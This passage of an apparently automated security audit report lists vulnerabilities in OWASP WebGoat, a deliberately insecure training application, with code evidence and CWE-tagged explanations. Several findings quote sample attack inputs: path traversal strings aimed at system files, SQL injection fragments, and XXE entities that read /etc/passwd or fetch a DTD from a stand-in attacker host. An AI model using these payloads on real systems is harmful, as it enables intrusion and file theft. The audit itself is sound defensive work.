    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }

    // @RequestMapping(path = {"user/{username}","/"}, method = RequestMethod.DELETE, consumes =
    // "application/json", produces = "application/json")
    // TODO implement delete method with id param and authorization

  }
```
- **Explanation**: The user creation endpoint performs no authorization check and directly persists the supplied `User` entity. The admin-only handler at line 67 checks `currentUser.isAdmin()`, showing that `User` contains an admin flag. An attacker can therefore POST a JSON body containing `"isAdmin": true` to either path and create an administrative user, leading to privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java



### [HIGH] Open Redirect
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
    @GetMapping("/OpenRedirect/realRedirect")
    public ModelAndView real(@RequestParam("url") String url) {
      // Intentionally vulnerable: no validation
      return new ModelAndView("redirect:" + url);
    }
```
- **Explanation**: The application uses an attacker-controlled `url` request parameter directly in a Spring MVC redirect target without validating or sanitizing it. An attacker can craft a URL such as `/OpenRedirect/realRedirect?url=https://evil.example` and trick a victim into visiting it. The victim is redirected to an external site, which can be used for phishing, credential harvesting, malware delivery, or bypassing client-side security controls that rely on trusted redirect domains.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java



### [HIGH] Path traversal via user-controlled `fullName` in profile upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```
  public AttackResult uploadFileHandler(
      @RequestParam("uploadedFile") MultipartFile file,
      @RequestParam(value = "fullName", required = false) String fullName,
      @CurrentUsername String username) {
    return super.execute(file, fullName, username);
  }
```
- **Explanation**: The `fullName` request parameter is attacker-controlled and forwarded directly to the base upload handler without visible validation, sanitization, or path normalization. In the WebGoat path-traversal lesson, this value is used as part of the destination file path for the uploaded profile picture. An attacker can supply values containing `../` sequences or absolute path fragments to write outside the intended per-user upload directory. This can allow overwriting other users' files, planting files in unintended locations, or potentially achieving code execution if the application server can write to sensitive or executable paths.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java



### [CRITICAL] Path traversal in profile upload file name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
      var uploadedFile = new File(uploadDirectory, fullName);
      uploadedFile.createNewFile();
      FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly to resolve the destination file without validation, normalization, or containment checks. An attacker can supply values such as `../../../../tmp/evil.jsp`, `../../webapps/app/evil.jsp`, or an absolute path, causing the uploaded file bytes to be written outside the intended user upload directory. The `attemptWasMade` and `solvedIt` checks occur only after `createNewFile()` and `FileCopyUtils.copy()` have already executed, so the file write or overwrite has already happened. This can lead to arbitrary file creation/overwrite, webshell deployment, configuration tampering, or code execution depending on filesystem permissions and application layout.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java



### [HIGH] Path Traversal via Insufficient Sanitization of File Name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
    return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The handler attempts to prevent path traversal by removing the literal substring `../` from the user-supplied `fullName`. However, `String.replace` removes all original occurrences without reprocessing the resulting string. An attacker can submit `....//`, which is transformed into `../` after replacement. If `ProfileUploadBase.execute` uses this value to construct the destination file path, the attacker can escape the intended upload directory and write files outside it, potentially overwriting application files or placing attacker-controlled content in sensitive locations.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java



### [HIGH] Path Traversal via URL-Encoded Query Parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93`
- **CWE**: CWE-22
- **Evidence**:
```
      var queryParams = request.getQueryString();
      if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
        return ResponseEntity.badRequest()
            .body("Illegal characters are not allowed in the query params");
      }
      try {
        var id = request.getParameter("id");
        var catPicture =
            new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

        if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
          return ResponseEntity.ok()
              .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
              .body(FileCopyUtils.copyToByteArray(catPicture));
        }
```
- **Explanation**: The code validates the raw query string for literal `..` and `/`, but `request.getParameter("id")` receives URL-decoded values. An attacker can bypass the check by using URL-encoded traversal sequences such as `%2e%2e%2f`, for example `?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`. The decoded value is then concatenated into a `File` path without canonicalization or containment checks, allowing access to files outside `catPicturesDirectory`, including the secret file and potentially other `.jpg` files or directory listings.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java



### [CRITICAL] Zip Slip path traversal during zip extraction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
        ZipFile zip = new ZipFile(uploadedZipFile.toFile());
        Enumeration<? extends ZipEntry> entries = zip.entries();
        while (entries.hasMoreElements()) {
          ZipEntry e = entries.nextElement();
          File f = new File(tmpZipDirectory.toFile(), e.getName());
          InputStream is = zip.getInputStream(e);
          Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
        }
```
- **Explanation**: The application extracts ZIP entries using `e.getName()` directly as a file path relative to `tmpZipDirectory`, without normalizing or validating the entry name. An attacker can craft a ZIP archive containing entry names such as `../../evil.txt`, `../../../webgoat/user/profile.png`, or an absolute path. `new File(tmpZipDirectory.toFile(), e.getName())` will resolve those names outside the intended temporary directory, and `Files.copy(..., REPLACE_EXISTING)` will write or overwrite files anywhere the application process has permission. This can overwrite user profile images, application resources, configuration files, or other writable files, potentially leading to privilege escalation, application compromise, or remote code execution depending on what is overwritten.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java



### [HIGH] Authentication bypass via client-controlled cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:95`
- **CWE**: CWE-287
- **Evidence**:
```
      if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
          return success(this).build();
        }
```
- **Explanation**: The login flow trusts the `spoof_auth` cookie as the sole authentication credential. The cookie value is decoded and used directly as the username without server-side session validation or cryptographic integrity/signature. An attacker can craft a valid encoded cookie for the target username and authenticate without knowing the password.

### [HIGH] Hardcoded credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid usernames and passwords are embedded directly in the source code. If the source code, compiled artifact, or repository is exposed, attackers can authenticate as any hardcoded account. Passwords are also stored in plaintext.

### [LOW] Missing HttpOnly flag on authentication cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```
      Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
      newCookie.setPath("/WebGoat");
      newCookie.setSecure(true);
      response.addCookie(newCookie);
```
- **Explanation**: The authentication cookie is created without the `HttpOnly` flag. If the application is vulnerable to XSS, JavaScript running in the victim’s browser can read the cookie and reuse it to impersonate the user.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java



### [HIGH] Insecure encoding without integrity allows cookie spoofing
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-345
- **Evidence**:
```
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    if (encodedValue == null) {
      return null;
    }

    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The encoding is purely reversible obfuscation and provides no confidentiality or integrity. `decode()` only strips a fixed-length suffix and never verifies that the removed suffix matches the server-side `SALT`. An attacker can therefore craft an arbitrary cookie value by choosing any 10-character suffix, reversing `desiredValue + suffix`, then hex-encoding and Base64-encoding the result. If this encoded value is used in cookies for sessions, identity, roles, or authorization state, an attacker can spoof or tamper with it, potentially leading to session hijacking or privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java



### [CRITICAL] SQL Injection via Unparameterized Query Concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
        query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `userid_6a` request parameter is directly concatenated into the SQL query and executed with `Statement.executeQuery(query)`. An attacker can supply crafted input to break out of the string literal and inject arbitrary SQL. The regex check in `unionQueryChecker` is not a reliable defense and can be bypassed. This allows attackers to read sensitive data from the database, such as user credentials, modify or delete data, or potentially execute additional database operations depending on the database privileges.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java



### [CRITICAL] SQL Injection via String Concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java`:49
- **CWE**: CWE-89
- **Evidence**:
```
    String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";

    try (Connection connection = dataSource.getConnection()) {
      try {
        Statement statement =
            connection.createStatement(
                ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
        ResultSet results = statement.executeQuery(query);
```
- Explanation: The `action_string` request parameter is concatenated directly into a SQL query and executed with `Statement.executeQuery()`. An attacker can supply quotes, SQL operators, comments, or `UNION` clauses to break out of the intended `LIKE` string, read arbitrary database tables, bypass checks, modify or delete data, and potentially execute database-specific commands depending on the backend.

### [HIGH] Reflected Cross-Site Scripting via Unescaped Exception Message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java`:80
- **CWE**: CWE-79
- **Evidence**:
```
                    "<span class='feedback-negative'>"
                        + e.getMessage()
                        + "</span><br>"
                        + output.toString())
```
- Explanation: The SQL exception message is inserted into an HTML output string without escaping. An attacker can trigger a SQL syntax error with a payload containing HTML/JavaScript; database error messages commonly include the offending SQL statement, which contains the attacker-controlled input. Because the output is rendered as HTML, the payload can execute in the victim’s browser, enabling session theft, UI modification, or actions performed as the victim.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java



### [CRITICAL] SQL Injection via Unsanitized `userid` Parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
    protected AttackResult injectableQuery(String login_count, String accountName) {
      String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
      try (Connection connection = dataSource.getConnection()) {
        PreparedStatement query =
            connection.prepareStatement(
                queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL query string before being passed to `PreparedStatement`. Although `login_count` is safely bound as a parameter, `accountName` is not. An attacker can supply malicious SQL fragments in `userid` (e.g., `1=1 OR 1=1`, subqueries, or UNION payloads) to alter query logic, bypass intended filtering, and read or manipulate data from the database.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java



### [CRITICAL] SQL Injection via Unsanitized Request Parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
```
- **Explanation**: The `name` and `auth_tan` HTTP request parameters are concatenated directly into a SQL `SELECT` statement and executed with `Statement.executeQuery`. An attacker can insert SQL metacharacters (e.g., `' OR '1'='1`, `UNION SELECT`, comments) to alter query logic, bypass the intended filter, and read or manipulate database contents.

### [MEDIUM] Cross-Site Scripting via Unescaped Database Values in HTML Output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: `generateTable` builds HTML by concatenating raw `ResultSet` values. No HTML encoding is applied. Because the preceding SQL injection allows an attacker to return arbitrary values (or if database values contain HTML), the browser can execute injected JavaScript. This can lead to session theft, CSRF token theft, or actions performed as the victim.

### [LOW] Information Exposure via Raw Exception Messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-209
- **Evidence**:
```
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: SQL and general exception messages are returned directly to the client. JDBC exceptions can disclose SQL syntax, database type, schema details, or fragments of the injected query, assisting SQL injection attacks. The message is also inserted into HTML without encoding.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java



### [CRITICAL] SQL Injection via User-Controlled Query Concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL string and later executed via `Statement.execute(queryInjection)` at line 65. An attacker can inject SQL syntax into either parameter to alter the query logic, bypass authentication checks, read data, or execute additional SQL statements (such as `UPDATE`) depending on database support. This results in arbitrary SQL execution against the `employees` table and full compromise of the affected data.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java



### [CRITICAL] Unsafe XStream Deserialization of User-Supplied XML
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
      contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The endpoint passes attacker-controlled XML directly to `XStream.fromXML()` without configuring an XStream security whitelist or disabling dangerous types. XStream can instantiate arbitrary classes and invoke methods during deserialization, allowing remote code execution or other dangerous side effects. The prior string replacements only remove characters such as `+`, newlines, and spaces around angle brackets, which does not prevent malicious XML structures, attributes, entities, or class references.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java



### [HIGH] Reflected Cross-Site Scripting via Unescaped Request Parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
    StringBuilder cart = new StringBuilder();
    cart.append("Thank you for shopping at WebGoat. <br />Your support is appreciated<hr />");
    cart.append("<p>We have charged credit card:" + field1 + "<br />");
    cart.append("                             ------------------- <br />");
    cart.append("                               $" + totalSale);

    // init state
    if (userSessionData.getValue("xss-reflected1-complete") == null) {
      userSessionData.setValue("xss-reflected1-complete", "false");
    }

    if (XSS_PATTERN.test(field1)) {
      userSessionData.setValue("xss-reflected-5a-complete", "true");
      if (field1.toLowerCase().contains("console.log")) {
        return success(this)
            .feedback("xss-reflected-5a-success-console")
            .output(cart.toString())
            .build();
      } else {
        return success(this)
            .feedback("xss-reflected-5a-success-alert")
            .output(cart.toString())
            .build();
      }
    } else {
      userSessionData.setValue("xss-reflected1-complete", "false");
      return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
    }
```
- **Explanation**: The `field1` request parameter is taken directly from user input and concatenated into an HTML string without output encoding or sanitization. That HTML is then returned in the `output` field of the response, where it can be rendered by the browser. The `XSS_PATTERN` check is only a narrow blacklist for specific `<script>` payloads and does not prevent other XSS vectors. Additionally, even when the pattern check fails, the response still includes the unsanitized `cart` output, so an attacker can inject arbitrary HTML or JavaScript into `field1` and have it executed in a victim’s browser. This can lead to session theft, credential harvesting, or unauthorized actions performed as the victim.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java



### [CRITICAL] XML External Entity (XXE) via insecure XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
      Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts a raw XML request body and parses it using a non-secure XML parser configuration (`false`). An attacker can submit a malicious XML payload containing a DOCTYPE and external entity definitions to read local files, such as the per-user `secret.txt` created by this lesson, and exfiltrate the contents through an external entity request or other side channel. This can also enable SSRF against internal services and denial-of-service through XML entity expansion.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java



### [HIGH] XML External Entity (XXE) via conditionally disabled external-entity restrictions
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611
- **Evidence**:
```
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The XML parser is created with default settings and only restricts external DTD/schema access when `securityEnabled` is true. If the caller passes `false`, attacker-supplied XML can contain external entity references, for example `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`. The parser resolves the entity and JAXB unmarshals the expanded content into the `Comment` object, enabling file disclosure, SSRF/port scanning, or denial of service through entity expansion.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java



### [CRITICAL] XML External Entity (XXE) via insecure XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
          Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: An attacker can send a POST request to `/xxe/content-type` with `Content-Type: application/xml` and an XML body containing a malicious DOCTYPE/external entity. Because the endpoint explicitly requests non-secure XML parsing (`false`), the XML parser may resolve external entities, allowing the attacker to read arbitrary local files (for example, `file:///etc/passwd`) or potentially perform SSRF. The extracted entity content is stored in the comment text, leading to sensitive data disclosure.

### [LOW] Sensitive information exposure via stack trace returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:65`
- **CWE**: CWE-209
- **Evidence**:
```
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: When XML parsing fails, the full Java stack trace is returned to the client in the response output. An attacker can trigger parsing errors to obtain internal application details, file paths, class names, library versions, or parser-specific error information, which can assist further exploitation.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java



### [CRITICAL] XML External Entity (XXE) in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:48`
- **CWE**: CWE-611
- **Evidence**:
```
  @PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
  @ResponseBody
  public AttackResult createNewComment(
      @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
    String error = "";
    try {
      var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML in `commentStr` and parses it with `comments.parseXml(commentStr, false)`, where the `false` flag disables the secure XML parser configuration. An attacker can submit XML containing external entities or external parameter entities, such as `<!ENTITY x SYSTEM "file:///etc/passwd">` or `<!ENTITY % x SYSTEM "http://attacker.example/evil.dtd">`. The XML parser will fetch the referenced resource and include its content in the parsed comment text, enabling arbitrary local file disclosure, server-side request forgery, and denial of service.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java



### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
      var destinationDir = new File(fileLocation, username);
      destinationDir.mkdirs();
      // DO NOT use multipartFile.transferTo(), see
      // https://stackoverflow.com/questions/60336929/java-nio-file-nosuchfileexception-when-file-transferto-is-called
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: The upload handler uses the user-controlled `multipartFile.getOriginalFilename()` directly in `Path.resolve()` without normalizing, validating, or stripping path separators. A malicious authenticated user can submit a multipart file with a filename such as `../../../../etc/cron.d/evil`, `../../app/config/application.properties`, or an absolute path like `/tmp/evil.txt`. `Path.resolve()` will return a path outside the intended per-user upload directory, and `Files.copy()` will write attacker-controlled content there. `Files.deleteIfExists()` can also delete the target file before replacement. This enables arbitrary file write and potentially deletion, which can lead to application compromise, privilege escalation, or remote code execution depending on what filesystem locations are writable by the server process.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java



_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java



### [CRITICAL] Plaintext password handling via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84`
- **CWE**: CWE-256
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: The application registers `NoOpPasswordEncoder`, which means user passwords are neither hashed nor encoded. Passwords are stored and compared in plaintext, so any database exposure, backup leak, log leak, or local file disclosure directly reveals user credentials. This also enables credential stuffing against other services if users reuse passwords.

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
      .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is globally disabled. Because the application uses session-based authentication via `formLogin` and `oauth2Login`, an attacker can trick an authenticated user into submitting state-changing requests to protected endpoints. This can allow unauthorized actions such as password changes, file uploads, or other application-specific operations depending on the exposed endpoints.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java



_No vulnerabilities found._

## src/main/resources/application-webgoat.properties



### [HIGH] Spring Boot Actuator sensitive endpoints exposed
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The configuration exposes Spring Boot Actuator endpoints including `/actuator/env` and `/actuator/configprops`. If these endpoints are reachable without authentication, an attacker can retrieve environment variables, configuration properties, and infrastructure details. This can disclose secrets such as keystore passwords, OAuth credentials, database settings, or internal service information, enabling further attacks.

### [HIGH] Verbose stack trace disclosure
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Stack traces are always included in error responses. An attacker can trigger application errors and receive detailed stack traces containing internal class names, file paths, library versions, SQL fragments, or configuration details. This information disclosure can be used to fingerprint the application and craft targeted attacks.

### [MEDIUM] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-type=${WEBGOAT_KEYSTORE_TYPE:PKCS12}
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
server.ssl.key-alias=${WEBGOAT_KEY_ALIAS:goat}
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: If SSL is enabled and `WEBGOAT_KEYSTORE_PASSWORD` is not provided, the application uses the hardcoded default password `password` for the bundled keystore. Because the keystore file and key alias are also known, an attacker with access to the application package or source repository can extract the private key, impersonate the server, or decrypt TLS traffic.

## src/main/resources/lessons/jwt/js/jwt-refresh.js



### [HIGH] Hardcoded Credential in Client-Side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded directly in client-side JavaScript, making it visible to anyone who views the page source or browser dev tools. An attacker can extract the credential and use it to authenticate as the associated user, leading to account takeover or unauthorized access to protected JWT endpoints.

### [MEDIUM] Insecure Storage of JWT Tokens in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: The application stores bearer access and refresh tokens in `localStorage`, which is accessible to any JavaScript running on the same origin and is not protected by browser mechanisms such as `HttpOnly`. If the application is vulnerable to XSS, or if an attacker has local access to the browser profile, the tokens can be stolen and reused to impersonate the user or maintain persistent access.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js



### [HIGH] DOM Cross-Site Scripting via unsanitized feedback/output HTML rendering
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171`
- **CWE**: CWE-79
- **Evidence**:
```
            renderFeedback: function (feedback) {
                var s = this.removeSlashesFromJSON(feedback);
                this.$curFeedback.html(polyglot.t(s) || "");
                this.$curFeedback.show(400)

            },

            renderOutput: function (output) {
                var s = this.removeSlashesFromJSON(output);
                this.$curOutput.html(polyglot.t(s) || "");
                this.$curOutput.show(400)
            },
```
- **Explanation**: The view receives `feedback` and `output` from server AJAX responses and renders them with jQuery `.html()` without HTML escaping or sanitization. `removeSlashesFromJSON()` only strips backslash escapes and does not neutralize HTML/JavaScript; `polyglot.t()` also does not sanitize HTML. If the server returns user-controlled or attacker-influenced content in `feedback` or `output` (including the 403 `responseText` path in `onErrorResponse`), an attacker can inject HTML/JavaScript that executes in the victim’s browser, enabling session theft, CSRF token theft, UI redressing, or arbitrary actions performed as the victim.
